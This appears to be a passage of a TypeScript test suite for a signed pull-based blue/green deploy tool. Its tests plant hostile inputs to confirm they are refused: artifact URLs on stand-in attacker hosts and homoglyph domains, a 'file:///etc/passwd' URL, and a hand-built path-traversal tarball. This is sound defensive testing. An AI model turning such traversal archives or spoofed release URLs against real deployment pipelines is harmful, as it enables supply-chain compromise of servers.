// pull-deploy tests. The end-to-end run is real, in /tmp/bedrock-*: real signed releases in a fake local GitHub release
// store, real tar.gz unpacking, real symlink swaps, real node app processes on the blue/green ports and a real loopback
// proxy standing in for kamal-proxy (switches only to a target answering /up, like kamal-proxy deploy). Planted
// faults: a flipped artifact byte, a release whose /up fails, one whose public smoke fails after the swap, http and
// non-GitHub artifact URLs, a foreign signing key, a tag mutation, a path-traversal tarball, the kill switch, a held
// lock. Generators are checked by their validators, by systemd-analyze (verify + security) and by running the polkit
// rule and the restic restore drill for real.
import assert from 'node:assert/strict'
import { type ChildProcess, spawn, spawnSync } from 'node:child_process'
import { createHash, generateKeyPairSync, randomUUID } from 'node:crypto'
import { mapBounded } from '../contract/contract.api.ts'
import { chmodSync, existsSync, mkdirSync, readdirSync, readFileSync, readlinkSync, statSync, writeFileSync } from 'node:fs'
import { createServer, request, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { join } from 'node:path'
import { describe, test, type TestContext } from 'node:test'
import { setTimeout as delay } from 'node:timers/promises'
import { runInNewContext } from 'node:vm'
import { gzipSync } from 'node:zlib'
import { packTarGz, readTarGz } from '../archive/index.ts'
import { fakeBin, loopbackPorts, makeTmp, must, put, requireTool, ROOT, type Ran } from '../../test-support/harness.ts'
import * as pd from './pull-deploy.ts'

// ------------------------------------------------------------------------------------------------- helpers
function spawnAsync(
  cmd: string, args: readonly string[], opts: { cwd?: string; env?: NodeJS.ProcessEnv; input?: string; timeoutMs?: number } = {},
): Promise<Ran> {
  return new Promise((done) => {
    const p = spawn(cmd, [...args], {
      cwd: opts.cwd, env: opts.env, stdio: ['pipe', 'pipe', 'pipe'], timeout: opts.timeoutMs ?? 120_000, killSignal: 'SIGKILL',
    })
    let stdout = '', stderr = ''
    p.stdout.on('data', (d: Buffer) => { stdout += d.toString() })
    p.stderr.on('data', (d: Buffer) => { stderr += d.toString() })
    p.on('error', (e) => { done({ status: -1, stdout, stderr: `${stderr}\n${e.message}` }) })
    p.on('close', (code) => { done({ status: code ?? -1, stdout, stderr }) })
    if (opts.input !== undefined) p.stdin.write(opts.input)
    p.stdin.end()
  })
}
function runTsAsync(
  script: string, args: readonly string[], opts: { cwd?: string; env?: NodeJS.ProcessEnv; timeoutMs?: number } = {},
): Promise<Ran> {
  const env: NodeJS.ProcessEnv = { ...process.env, ...opts.env }
  delete env['NODE_TEST_CONTEXT']
  return spawnAsync(process.execPath, [join(ROOT, script), ...args], {
    cwd: opts.cwd ?? ROOT, env, ...(opts.timeoutMs === undefined ? {} : { timeoutMs: opts.timeoutMs }),
  })
}
const keys = (): { pub: string; priv: string } => {
  const { publicKey, privateKey } = generateKeyPairSync('ed25519')
  return { pub: publicKey.export({ type: 'spki', format: 'pem' }).toString(), priv: privateKey.export({ type: 'pkcs8', format: 'pem' }).toString() }
}
const commitFor = (s: string): string => createHash('sha256').update(s).digest('hex').slice(0, 40) // a 40-hex commit id
const sha256 = (b: Uint8Array): string => createHash('sha256').update(b).digest('hex')
const okv = <T>(p: { ok: true; value: T } | { ok: false; error: string }): T => {
  if (!p.ok) assert.fail(`expected ok, got: ${p.error}`)
  return p.value
}
const errv = (p: { ok: boolean; error?: string }): string => {
  assert.equal(p.ok, false, 'expected a refusal')
  return p.error ?? ''
}

/** The release app: /up = liveness, /healthz = smoke with its version, / = page. Says when it listens. Drains on SIGTERM. */
const SERVER = `import { createServer } from 'node:http'
import { readFileSync } from 'node:fs'
const meta = JSON.parse(readFileSync(new URL('./meta.json', import.meta.url), 'utf8'))
const server = createServer((req, res) => {
  if (req.url === '/up') { res.writeHead(meta.up); res.end('up'); return }
  if (req.url === '/healthz') { res.writeHead(meta.smoke, { 'content-type': 'application/json' }); res.end(JSON.stringify({ version: meta.smokeVersion ?? meta.version })); return }
  res.writeHead(200, { 'content-type': 'text/plain' }); res.end('hello from ' + meta.version)
})
server.listen(Number(process.env.PORT), '127.0.0.1', () => console.log('listening'))
process.on('SIGTERM', () => { server.close(() => process.exit(0)); server.closeIdleConnections() })
`

const DOMAIN = 'app.acme.test'

interface LoopProxy { readonly port: number; upstream: number | null; readonly server: Server }
/** Stand-in for kamal-proxy: routes Host app.acme.test to the current upstream; switches only to a target whose /up is 200. */
async function startProxy(): Promise<LoopProxy> {
  const p: { port: number; upstream: number | null; server: Server } = { port: 0, upstream: null, server: createServer() }
  p.server.on('request', (req, res) => {
    const up = p.upstream
    if (req.headers.host !== DOMAIN) { res.writeHead(404); res.end(); return }
    if (up === null) { res.writeHead(502); res.end(); return }
    const fwd = request({ host: '127.0.0.1', port: up, path: req.url, method: req.method, headers: req.headers, agent: false }, (r) => { res.writeHead(r.statusCode ?? 502, r.headers); r.pipe(res) })
    fwd.on('error', () => { if (!res.headersSent) res.writeHead(502); res.end() })
    req.pipe(fwd)
  })
  await new Promise<void>((r) => { p.server.listen(0, '127.0.0.1', r) })
  p.port = (p.server.address() as AddressInfo).port
  return p
}

interface Store { readonly dir: string; readonly fetched: string[] }
/** Publish one release into the fake GitHub release store and make it `latest`. */
function publish(store: Store, k: { priv: string }, o: { version: string; commit?: string; up?: number; smoke?: number; smokeVersion?: string; app?: string; tamper?: boolean; url?: string; signWith?: string; rawArtifact?: Uint8Array }): pd.ReleaseManifest {
  const src = join(store.dir, 'src', `${o.version}-${randomUUID()}`)
  put(src, { 'server.mjs': SERVER, 'meta.json': { version: o.version, up: o.up ?? 200, smoke: o.smoke ?? 200, ...(o.smokeVersion === undefined ? {} : { smokeVersion: o.smokeVersion }) } })
  const packed = okv(pd.packRelease(src, { app: o.app ?? 'acme-web', version: o.version, commit: o.commit ?? commitFor(o.version), repo: 'acme/web', tag: `v${o.version}`, privateKeyPem: k.priv }))
  let artifact = packed.artifact
  let manifest = packed.manifest
  if (o.rawArtifact !== undefined) {
    artifact = o.rawArtifact
    manifest = { ...manifest, artifact: { ...manifest.artifact, sha256: sha256(artifact), bytes: artifact.byteLength } }
  }
  if (o.url !== undefined) manifest = { ...manifest, artifact: { ...manifest.artifact, url: o.url } }
  const text = pd.renderManifest(manifest)
  const sig = pd.signManifest(text, o.signWith ?? k.priv)
  const stored = new Uint8Array(artifact)
  if (o.tamper === true) stored[Math.floor(stored.length / 2)] = (stored[Math.floor(stored.length / 2)] ?? 0) ^ 0x01
  put(store.dir, { [`gh/download/v${o.version}/${packed.assetName}`]: '', 'gh/latest/download/manifest.json': text, 'gh/latest/download/manifest.json.sig': `${sig}\n` })
  writeFileSync(join(store.dir, 'gh', 'download', `v${o.version}`, packed.assetName), stored)
  return manifest
}

interface Rig { readonly cfg: pd.DeployConfig; readonly io: pd.PollIo; readonly store: Store; readonly proxy: LoopProxy; readonly root: string; readonly children: Map<pd.Slot, ChildProcess>; readonly logs: string[]; readonly killFile: string }

async function rig(t: TestContext, k: { pub: string }, extra: Readonly<Record<string, unknown>> = {}): Promise<Rig> {
  const tmp = makeTmp(t, 'pull-e2e')
  const root = join(tmp, 'srv')
  const store: Store = { dir: join(tmp, 'store'), fetched: [] }
  const proxy = await startProxy()
  const [blue, green, https] = await loopbackPorts(3)
  put(tmp, { 'etc/release.pub': k.pub })
  const killFile = join(tmp, 'etc', 'release-config.json')
  writeFileSync(killFile, releaseConfig({ global: false, backends: [], brands: [] }))
  const cfg = okv(pd.parseDeployConfig(JSON.stringify({
    schema: pd.CONFIG_SCHEMA, app: 'acme-web', domain: DOMAIN, source: { owner: 'acme', repo: 'web' }, allowedSources: ['acme/web'],
    publicKeyFile: join(tmp, 'etc', 'release.pub'), root, slots: { blue, green }, proxy: { httpPort: proxy.port, httpsPort: https },
    health: { path: '/up', smokePath: '/healthz', attempts: 40, intervalMs: 25, timeoutMs: 1000 }, keepReleases: 3,
    killSwitch: { file: killFile, backend: 'web', brand: 'acme' }, ...extra,
  })))
  const children = new Map<pd.Slot, ChildProcess>()
  const logs: string[] = []
  const stopSlot = async (slot: pd.Slot): Promise<void> => {
    const c = children.get(slot)
    children.delete(slot)
    if (c === undefined || c.exitCode !== null || c.signalCode !== null) return
    await new Promise<void>((r) => { c.once('exit', () => r()); c.kill('SIGTERM') })
  }
  const io: pd.PollIo = {
    fetchBytes: async (url, maxBytes) => {
      store.fetched.push(url)
      const u = new URL(url)
      const rel = u.pathname.replace(/^\/acme\/web\/releases\//, '')
      const bytes = readFileSync(join(store.dir, 'gh', rel))
      if (bytes.byteLength > maxBytes) throw new Error(`over ${maxBytes} bytes`)
      return new Uint8Array(bytes)
    },
    startSlot: async (slot) => {
      await stopSlot(slot)
      const env: NodeJS.ProcessEnv = { ...process.env, PORT: String(cfg.slots[slot]) }
      delete env['NODE_TEST_CONTEXT']
      const app = spawn(process.execPath, [join(root, `slot-${slot}`, 'server.mjs')], { env, stdio: ['ignore', 'pipe', 'ignore'] })
      children.set(slot, app)
      // Until it listens (or dies): on a busy machine Node alone can take longer to start than the gate's 40 x 25 ms.
      await new Promise<void>((r) => { app.stdout.once('data', () => r()); app.once('exit', () => r()) })
    },
    stopSlot,
    switchTraffic: async (_slot, port) => {
      const r = await pd.httpGet(`http://127.0.0.1:${port}/up`, 1000, null)
      if (r.status !== 200) throw new Error(`target 127.0.0.1:${port} is not healthy (${r.error ?? `HTTP ${r.status}`})`)
      proxy.upstream = port
    },
    get: pd.httpGet,
    sleep: (ms) => delay(ms),
    readText: (p) => { try { return readFileSync(p, 'utf8') } catch { return null } },
    now: () => '2026-12-09T00:00:00.000Z',
    log: (l) => { logs.push(l) },
  }
  t.after(async () => {
    for (const s of pd.SLOTS) await stopSlot(s)
    await new Promise<void>((r) => { proxy.server.close(() => r()) })
  })
  return { cfg, io, store, proxy, root, children, logs, killFile }
}

const viaProxy = (p: LoopProxy, path = '/'): Promise<pd.HttpResult> => pd.httpGet(`http://127.0.0.1:${p.port}${path}`, 2000, DOMAIN)
const ledgerOf = (root: string): pd.Ledger => okv(pd.parseLedger(readFileSync(join(root, 'ledger.json'), 'utf8')))
const releasesOf = (root: string): string[] => readdirSync(join(root, 'releases')).toSorted()
const running = (r: Rig, s: pd.Slot): boolean => { const c = r.children.get(s); return c !== undefined && c.exitCode === null && c.signalCode === null }
const releaseConfig = (ks: { global: boolean; backends: string[]; brands: string[] }): string => JSON.stringify({ schema: 'siso.release-config/2', killSwitch: ks, caps: { maxCommits: 60, maxMigrations: 8 }, flags: [] })

const baseConfig = (over: Record<string, unknown> = {}): Record<string, unknown> => ({
  schema: pd.CONFIG_SCHEMA, app: 'acme-web', domain: DOMAIN, source: { owner: 'acme', repo: 'web' }, allowedSources: ['acme/web'],
  publicKeyFile: '/etc/acme-web/release.pub', root: '/srv/acme-web', units: { nodeBin: process.execPath }, ...over,
})
const cfgOf = (over: Record<string, unknown> = {}): pd.DeployConfig => okv(pd.parseDeployConfig(JSON.stringify(baseConfig(over))))

// ------------------------------------------------------------------------------------------------ the e2e run
function registerE2eTests(): void {
test('e2e in /tmp: deploy, zero-drop blue/green swap, and every planted fault refused, rolled back or fenced', async (t) => {
  const k = keys()
  const r = await rig(t, k)
  const L = pd.layout(r.root)
  const dir = (m: pd.ReleaseManifest): string => `releases/${pd.releaseDirName(m)}`

  await t.test('first deploy v1.0.0: verified, unpacked, health-gated on blue, current swapped, public smoke passes', async () => {
    const m = publish(r.store, k, { version: '1.0.0' })
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.equal(res.outcome, 'deployed', res.detail)
    assert.equal(res.exit, 0)
    assert.equal(readlinkSync(L.current), dir(m))
    assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.0.0')
    assert.deepEqual([ledgerOf(r.root).current, ledgerOf(r.root).liveSlot], ['1.0.0', 'blue'])
  })

  const v11 = publish(r.store, k, { version: '1.1.0' })
  await t.test('v1.1.0 blue -> green with traffic flowing: no failed request, versions never flip back', async () => {
    const seen: string[] = []
    const ctl = { stop: false }
    const load = (async () => {
      while (!ctl.stop) { const x = await viaProxy(r.proxy); seen.push(x.status === 200 ? x.body : `HTTP ${x.status} ${x.error ?? ''}`) ; await delay(2) }
    })()
    const res = await pd.pollOnce(r.cfg, r.io)
    await delay(50)
    ctl.stop = true
    await load
    assert.equal(res.outcome, 'deployed', res.detail)
    const bad = seen.filter((s) => !s.startsWith('hello from '))
    assert.deepEqual(bad, [], `requests failed during the swap: ${bad.slice(0, 3).join(' | ')}`)
    const firstNew = seen.indexOf('hello from 1.1.0')
    assert.ok(firstNew > 0 && seen.slice(firstNew).every((s) => s === 'hello from 1.1.0'), 'traffic moved once and stayed on 1.1.0')
    t.diagnostic(`zero-drop swap: ${seen.length} requests through the proxy during the deploy, 0 failed (${firstNew} on 1.0.0, then ${seen.length - firstNew} on 1.1.0)`)
    assert.equal(readlinkSync(L.current), dir(v11))
    assert.equal(readlinkSync(L.previous), `releases/${releasesOf(r.root).find((d) => d.startsWith('1.0.0-')) ?? '?'}`)
    assert.equal(ledgerOf(r.root).liveSlot, 'green')
    assert.equal(running(r, 'blue'), false, 'the drained old slot is stopped')
  })

  await t.test('poll again: up-to-date, the artifact is not even downloaded', async () => {
    r.store.fetched.length = 0
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([res.outcome, res.exit], ['up-to-date', 0])
    assert.ok(r.store.fetched.every((u) => u.includes('/releases/latest/download/')), r.store.fetched.join(' '))
  })

  await t.test('PLANTED bad SHA-256 (one flipped artifact byte): rejected before unpack, nothing written', async () => {
    const before = releasesOf(r.root)
    publish(r.store, k, { version: '1.2.0', tamper: true })
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([res.outcome, res.exit], ['rejected', 1])
    assert.match(res.detail, /SHA-256 mismatch.*nothing unpacked/)
    assert.deepEqual(releasesOf(r.root), before)
    assert.equal(readlinkSync(L.current), dir(v11))
    assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.1.0')
  })

  await t.test('PLANTED failing /up: never takes traffic, current untouched, idle slot stopped, release quarantined', async () => {
    publish(r.store, k, { version: '1.3.0', up: 500 })
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([res.outcome, res.exit], ['failed-health', 1])
    assert.match(res.detail, /never became healthy on blue/)
    assert.equal(readlinkSync(L.current), dir(v11))
    assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.1.0')
    assert.equal(running(r, 'blue'), false)
    assert.equal(running(r, 'green'), true)
    r.store.fetched.length = 0
    const again = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([again.outcome, again.exit], ['refused', 1])
    assert.match(again.detail, /quarantined/)
    assert.ok(!r.store.fetched.some((u) => u.endsWith('.tar.gz')), 'a quarantined release is never downloaded again')
  })

  await t.test('PLANTED failing public smoke after the swap: automatic rollback of symlink and traffic, non-zero exit', async () => {
    const m = publish(r.store, k, { version: '1.4.0', smoke: 500 })
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([res.outcome, res.exit], ['rolled-back', 1], res.detail)
    assert.match(res.detail, /rolled back to 1\.1\.0 on green/)
    assert.equal(readlinkSync(L.current), dir(v11), 'current points at the previous healthy release again')
    assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.1.0')
    assert.equal(running(r, 'blue'), false)
    assert.equal(ledgerOf(r.root).entries.find((e) => e.version === m.version)?.status, 'failed')
  })

  await t.test('PLANTED http:, non-GitHub and unlisted-repo artifact URLs (validly signed): refused before download', async () => {
    for (const url of [
      'http://github.com/acme/web/releases/download/v1.5.0/acme-web-1.5.0.tar.gz',
      'https://evil.example/acme/web/releases/download/v1.5.0/acme-web-1.5.0.tar.gz',
      'https://github.com/mallory/web/releases/download/v1.5.0/acme-web-1.5.0.tar.gz',
      'https://github.com/acme/web/releases/latest/download/acme-web-1.5.0.tar.gz',
    ]) {
      publish(r.store, k, { version: '1.5.0', url })
      r.store.fetched.length = 0
      const res = await pd.pollOnce(r.cfg, r.io)
      assert.deepEqual([res.outcome, res.exit], ['rejected', 1], url)
      assert.ok(!r.store.fetched.some((u) => u.endsWith('.tar.gz')), `no artifact download for ${url}`)
    }
  })

  await t.test('PLANTED foreign signing key and a manifest edited after signing: rejected', async () => {
    publish(r.store, k, { version: '1.6.0', signWith: keys().priv })
    assert.match((await pd.pollOnce(r.cfg, r.io)).detail, /signature does not verify/)
    const m = publish(r.store, k, { version: '1.6.0' })
    const edited = pd.renderManifest({ ...m, artifact: { ...m.artifact, sha256: '0'.repeat(64) } })
    writeFileSync(join(r.store.dir, 'gh', 'latest', 'download', 'manifest.json'), edited)
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([res.outcome, res.exit], ['rejected', 1])
    assert.match(res.detail, /signature does not verify/)
  })

  await t.test('PLANTED tag mutation and downgrade: refused', async () => {
    publish(r.store, k, { version: '1.1.0', commit: commitFor('evil') })
    assert.match((await pd.pollOnce(r.cfg, r.io)).detail, /tag mutation: 1\.1\.0/)
    publish(r.store, k, { version: '1.0.9' })
    assert.match((await pd.pollOnce(r.cfg, r.io)).detail, /1\.0\.9 is not newer than 1\.4\.0/)
    publish(r.store, k, { version: '1.7.0', commit: commitFor('1.1.0') })
    assert.match((await pd.pollOnce(r.cfg, r.io)).detail, /already shipped as 1\.1\.0/)
  })

  await t.test('PLANTED path-traversal tarball (correct SHA, valid signature): refused by the unpacker, nothing outside', async () => {
    const before = releasesOf(r.root)
    publish(r.store, k, { version: '1.8.0', rawArtifact: rawTarGz([{ name: 'server.mjs', data: 'x' }, { name: '../../escaped.txt', data: 'pwned' }]) })
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([res.outcome, res.exit], ['rejected', 1])
    assert.match(res.detail, /unpacker.*\.\./)
    assert.equal(existsSync(join(r.root, 'escaped.txt')) || existsSync(join(r.root, '..', 'escaped.txt')), false)
    assert.deepEqual(releasesOf(r.root), before)
  })

  await t.test('kill switch: global, backend and brand levels block poll before any fetch; rollback still runs', async () => {
    publish(r.store, k, { version: '1.9.0' })
    for (const ks of [{ global: true, backends: [], brands: [] }, { global: false, backends: ['web'], brands: [] }, { global: false, backends: [], brands: ['acme'] }]) {
      writeFileSync(r.killFile, releaseConfig(ks))
      r.store.fetched.length = 0
      const res = await pd.pollOnce(r.cfg, r.io)
      assert.deepEqual([res.outcome, res.exit], ['killed', 3], JSON.stringify(ks))
      assert.deepEqual(r.store.fetched, [], 'no network call while killed')
    }
    writeFileSync(r.killFile, '{"schema": "siso.release-config/2", "schema": "siso.release-config/2"}')
    assert.match((await pd.pollOnce(r.cfg, r.io)).detail, /failing closed/)
    writeFileSync(r.killFile, releaseConfig({ global: true, backends: [], brands: [] }))
    const back = await pd.rollback(r.cfg, r.io)
    assert.deepEqual([back.outcome, back.exit], ['rolled-back', 0], back.detail)
    assert.equal(readlinkSync(L.current).startsWith('releases/1.0.0-'), true)
    assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.0.0')
    assert.equal(ledgerOf(r.root).entries.find((e) => e.version === '1.1.0')?.status, 'rolled-back')
  })

  await t.test('lock: a live holder fences the poll (75); a dead holder is a stale lock and is taken', async () => {
    writeFileSync(r.killFile, releaseConfig({ global: false, backends: ['other-backend'], brands: ['other-brand'] }))
    writeFileSync(L.lock, `${process.pid}\n`)
    const held = await pd.pollOnce(r.cfg, r.io)
    assert.deepEqual([held.outcome, held.exit], ['locked', 75])
    const dead = spawnSync(process.execPath, ['-e', 'process.stdout.write(String(process.pid))'], { encoding: 'utf8' }).stdout
    writeFileSync(L.lock, `${dead}\n`)
    const res = await pd.pollOnce(r.cfg, r.io)
    assert.equal(res.outcome, 'deployed', res.detail)
    assert.equal(existsSync(L.lock), false)
  })

  await t.test('after all of it: ledger, symlinks and traffic agree; old releases pruned to keepReleases', async () => {
    const l = ledgerOf(r.root)
    assert.equal(l.current, '1.9.0')
    assert.equal(pd.checkConsistency(L, l), null)
    assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.9.0')
    assert.ok(releasesOf(r.root).length <= r.cfg.keepReleases, releasesOf(r.root).join(' '))
    assert.ok(!releasesOf(r.root).some((d) => d.startsWith('.staging-')))
    t.diagnostic(`ledger: ${l.entries.map((e) => `${e.version}=${e.status}`).join(', ')}`)
  })
})

// ------------------------------------------------------------------------------------- decision boundaries
// Each test pins one decision a planted fault flipped without any test failing (re-audit #2, P2 P3 P4 P8 P9): the
// status the health gate accepts, the version the smoke check demands, the releases prune keeps, the app name a
// manifest must carry and the artifact size cap. Each is registered in mutants.json so siso-prove re-kills it.
const gateSpec = (expectVersion: string | null, attempts = 3): pd.GateSpec => ({ url: 'http://127.0.0.1:9/up', host: null, attempts, intervalMs: 0, timeoutMs: 100, expectVersion })
const scripted = (answers: readonly pd.HttpResult[]): Pick<pd.PollIo, 'get' | 'sleep'> & { calls: number } => {
  const io = { calls: 0, get: async (): Promise<pd.HttpResult> => answers[Math.min(io.calls++, answers.length - 1)] ?? { status: 0, body: '', error: 'none' }, sleep: async (): Promise<void> => {} }
  return io
}

test('health gate (P2): only HTTP 200 is healthy; 404, 401, 302, 204 and 499 all fail, 200 on the last attempt passes', async () => {
  for (const status of [404, 401, 302, 204, 499]) {
    const io = scripted([{ status, body: 'nope', error: null }])
    const why = errv(await pd.healthGate(gateSpec(null), io))
    assert.match(why, new RegExp(`not healthy after 3 attempts \\(last: HTTP ${status}\\)`))
    assert.equal(io.calls, 3, `HTTP ${status} is retried to the attempt budget, never accepted`)
  }
  const mixed = scripted([{ status: 404, body: '', error: null }, { status: 401, body: '', error: null }, { status: 302, body: '', error: null }])
  assert.match(errv(await pd.healthGate(gateSpec(null), mixed)), /last: HTTP 302/)
  assert.equal(okv(await pd.healthGate(gateSpec(null), scripted([{ status: 503, body: '', error: null }, { status: 404, body: '', error: null }, { status: 200, body: '', error: null }]))), 3)
})

test('smoke check (P3): the served version must equal the release version exactly', async () => {
  const body = (v: unknown): pd.HttpResult => ({ status: 200, body: JSON.stringify({ version: v }), error: null })
  assert.match(errv(await pd.healthGate(gateSpec('1.2.3', 1), scripted([body('0.0.0')]))), /serves version "0\.0\.0", expected 1\.2\.3/)
  assert.match(errv(await pd.healthGate(gateSpec('1.2.3', 1), scripted([body('1.2.3 ')]))), /expected 1\.2\.3/)
  assert.match(errv(await pd.healthGate(gateSpec('1.2.3', 1), scripted([body(null)]))), /expected 1\.2\.3/)
  assert.match(errv(await pd.healthGate(gateSpec('1.2.3', 1), scripted([{ status: 200, body: 'ok', error: null }]))), /not a JSON object/)
  assert.equal(okv(await pd.healthGate(gateSpec('1.2.3', 1), scripted([body('1.2.3')]))), 1)
})

test('prune (P4): keepReleases 1 removes the oldest release and never current or previous', (t) => {
  const root = makeTmp(t, 'pull-prune')
  const L = pd.layout(root)
  const entry = (version: string, dir: string): pd.LedgerEntry => ({ version, commit: commitFor(version), sha256: '0'.repeat(64), dir, status: 'live', at: '2026-12-09T00:00:00.000Z', reason: null })
  const dirs = ['1.0.0-aaaaaaaaaaaa', '1.1.0-bbbbbbbbbbbb', '1.2.0-cccccccccccc']
  for (const d of dirs) put(join(L.releases, d), { 'server.mjs': 'x' })
  const ledger: pd.Ledger = { schema: pd.LEDGER_SCHEMA, current: '1.2.0', previous: '1.1.0', liveSlot: 'blue', entries: dirs.map((d) => entry(d.slice(0, 5), d)) }
  assert.deepEqual(pd.prune(L, ledger, 1), ['1.0.0-aaaaaaaaaaaa'])
  assert.deepEqual(releasesOf(root), ['1.1.0-bbbbbbbbbbbb', '1.2.0-cccccccccccc'], 'current and previous survive a keep of 1')
  assert.deepEqual(pd.prune(L, ledger, 1), [], 'nothing left that may go')
})

test('manifest app (P8) and artifact cap (P9): one character off is rejected; cap + 1 is rejected before download, the cap itself deploys', async (t) => {
  const k = keys()
  const wrongApp = await rig(t, k)
  publish(wrongApp.store, k, { version: '2.0.0', app: 'acme-wec' })
  wrongApp.store.fetched.length = 0
  const res = await pd.pollOnce(wrongApp.cfg, wrongApp.io)
  assert.deepEqual([res.outcome, res.exit], ['rejected', 1], res.detail)
  assert.match(res.detail, /manifest is for acme-wec, this box runs acme-web/)
  assert.ok(!wrongApp.store.fetched.some((u) => u.endsWith('.tar.gz')), 'no asset download for a foreign app')

  const probe = await rig(t, k)
  const size = publish(probe.store, k, { version: '2.0.0' }).artifact.bytes
  const over = await rig(t, k, { maxArtifactBytes: size - 1 })
  publish(over.store, k, { version: '2.0.0' })
  over.store.fetched.length = 0
  const big = await pd.pollOnce(over.cfg, over.io)
  assert.deepEqual([big.outcome, big.exit], ['rejected', 1], big.detail)
  assert.match(big.detail, new RegExp(`artifact is ${size} bytes, over maxArtifactBytes ${size - 1}`))
  assert.ok(!over.store.fetched.some((u) => u.endsWith('.tar.gz')), 'the cap holds before the download starts')
  const exact = await rig(t, k, { maxArtifactBytes: size })
  publish(exact.store, k, { version: '2.0.0' })
  const fits = await pd.pollOnce(exact.cfg, exact.io)
  assert.equal(fits.outcome, 'deployed', fits.detail)
})

test('deploy path (P2, P3): a slot whose /up answers 404 fails health; a release serving the wrong version rolls back', async (t) => {
  const k = keys()
  const r = await rig(t, k)
  const L = pd.layout(r.root)
  publish(r.store, k, { version: '1.0.0' })
  assert.equal((await pd.pollOnce(r.cfg, r.io)).outcome, 'deployed')
  const v1 = readlinkSync(L.current)
  publish(r.store, k, { version: '1.1.0', up: 404 })
  const notFound = await pd.pollOnce(r.cfg, r.io)
  assert.deepEqual([notFound.outcome, notFound.exit], ['failed-health', 1], notFound.detail)
  assert.match(notFound.detail, /HTTP 404/)
  assert.equal(readlinkSync(L.current), v1, 'current unchanged')
  assert.equal(ledgerOf(r.root).entries.find((e) => e.version === '1.1.0')?.status, 'failed')
  publish(r.store, k, { version: '1.2.0', smokeVersion: '0.0.0' })
  const wrong = await pd.pollOnce(r.cfg, r.io)
  assert.deepEqual([wrong.outcome, wrong.exit], ['rolled-back', 1], wrong.detail)
  assert.equal(readlinkSync(L.current), v1, 'rolled back to the release that served its own version')
  assert.equal((await viaProxy(r.proxy)).body, 'hello from 1.0.0')
})
}

// --------------------------------------------------------------------------------------------- unit checks
/** A tar.gz built without any of packTarGz's safety, to plant hostile entries. */
function rawTarGz(entries: readonly { name: string; data: string; type?: string; badSum?: boolean }[], trailing = ''): Uint8Array {
  const blocks: Buffer[] = []
  for (const e of entries) {
    const h = Buffer.alloc(512)
    h.write(e.name, 0, 100, 'utf8')
    h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116)
    h.write(`${Buffer.byteLength(e.data).toString(8).padStart(11, '0')}\0`, 124); h.write('00000000000\0', 136)
    h.write(e.type ?? '0', 156); h.write('ustar\0', 257); h.write('00', 263)
    let sum = 0
    for (let i = 0; i < 512; i++) sum += i >= 148 && i < 156 ? 32 : (h[i] ?? 0)
    h.write(`${(e.badSum === true ? sum + 1 : sum).toString(8).padStart(6, '0')}\0 `, 148)
    const d = Buffer.from(e.data)
    blocks.push(h, d, Buffer.alloc((512 - (d.length % 512)) % 512))
  }
  blocks.push(Buffer.alloc(1024), Buffer.from(trailing))
  return new Uint8Array(gzipSync(Buffer.concat(blocks)))
}

function registerUnitTests(): void {

test('release URLs: only canonical https github.com release assets; every planted lookalike refused', (t) => {
  const good = 'https://github.com/acme/web/releases/download/v1.0.0/acme-web-1.0.0.tar.gz'
  assert.deepEqual(okv(pd.parseReleaseUrl(good)), { owner: 'acme', repo: 'web', tag: 'v1.0.0', asset: 'acme-web-1.0.0.tar.gz' })
  assert.equal(okv(pd.parseReleaseUrl('https://github.com/acme/web/releases/latest/download/manifest.json')).tag, null)
  const planted: readonly string[] = [
    'http://github.com/acme/web/releases/download/v1.0.0/a.tar.gz', 'https://github.com.evil.example/acme/web/releases/download/v1/a.tgz',
    'https://evil.example/acme/web/releases/download/v1/a.tgz', 'https://user:pw@github.com/acme/web/releases/download/v1/a.tgz',
    'https://github.com:8443/acme/web/releases/download/v1/a.tgz', 'https://github.com./acme/web/releases/download/v1/a.tgz',
    'https://GITHUB.COM/acme/web/releases/download/v1/a.tgz', 'https://github.com/acme/web/releases/download/v1/../../x/a.tgz',
    'https://github.com/acme/web/releases/download/v1/%2e%2e%2fa.tgz', 'https://github.com/acme/web/releases/download/v1/a.tgz?x=1',
    'https://github.com/acme/web/releases/download/v1/a.tgz#f', 'https://github.com/acme/web/archive/refs/tags/v1.tar.gz',
    'https://raw.githubusercontent.com/acme/web/main/a.tgz', 'https://objects.githubusercontent.com/acme/web/releases/download/v1/a.tgz',
    'file:///etc/passwd', 'ftp://github.com/acme/web/releases/download/v1/a.tgz', ' https://github.com/acme/web/releases/download/v1/a.tgz',
    'https://github.com/acme/web/releases/download/v1/a b.tgz', 'https://gіthub.com/acme/web/releases/download/v1/a.tgz', 'https:\\\\github.com\\acme',
    'https://github.com/-acme/web/releases/download/v1/a.tgz', '', 'not a url',
    // suffix lookalikes: a host that merely ends in github.com is not github.com
    'https://evilgithub.com/acme/web/releases/download/v1/a.tgz', 'https://api.github.com/acme/web/releases/download/v1/a.tgz',
    'https://www.github.com/acme/web/releases/download/v1/a.tgz',
  ]
  for (const u of planted) assert.equal(pd.parseReleaseUrl(u).ok, false, u)
  assert.match(errv(pd.checkArtifactUrl('https://github.com/acme/web/releases/latest/download/a.tgz', ['acme/web'])), /pin a tag/)
  assert.match(errv(pd.checkArtifactUrl(good, ['acme/other'])), /not in allowedSources/)
  assert.equal(pd.checkArtifactUrl('https://github.com/Acme/Web/releases/download/v1.0.0/a.tgz', ['acme/web']).ok, true, 'owner/repo match case-insensitively, like GitHub')
  t.diagnostic(`release URL table: 2 accepted, ${planted.length} planted lookalikes refused`)
})

test('verifyReleaseArtifact: mandatory pinned SHA-256, constant-time compare, length, source; planted faults refused', () => {
  const k = keys()
  const bytes = packTarGz([{ path: 'server.mjs', data: Buffer.from('x'), executable: false }])
